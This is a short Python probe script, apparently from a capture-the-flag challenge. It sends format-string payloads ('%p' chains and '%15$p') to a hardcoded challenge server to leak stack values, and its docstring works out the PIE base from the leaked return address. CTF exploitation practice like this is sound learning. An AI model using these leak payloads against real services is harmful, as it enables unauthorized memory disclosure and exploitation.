"""
DYnasty (Shaastra) — format-string probing script

The first input is echoed with printf(input), so %p specifiers in
it leak stack/return values. This probe was used to find which
positional argument holds vuln()'s saved return address.

Findings:
  * sequential %p values walk through my own buffer qwords first,
    then a stack address (saved rbp), then a value ending in 20c
  * %15$p consistently leaks that ...20c value
  * 0x20c is the offset of the return address into main()
    (call vuln at 0x1207, instruction length 5 -> return at 0x120c)
  * therefore: PIE base = leak(%15$p) - 0x120c

    python probe.py
"""

import socket

HOST = "34.100.195.217"
PORT = 5000


def trial(payload: bytes) -> bytes:
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        s.settimeout(2)
        s.recv(4096)  # "Enter input: "
        s.sendall(payload + b"\n")
        out = b""
        try:
            while b"again" not in out:
                chunk = s.recv(4096)
                if not chunk:
                    break
                out += chunk
        except socket.timeout:
            pass
        return out


def main() -> None:
    probes = [
        b"AAAA.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p",
        b"%14$p.%15$p.%16$p",
    ]
    for payload in probes:
        print("payload:", payload)
        print("response:", trial(payload).decode(errors="ignore").strip())
        print()


if __name__ == "__main__":
    main()
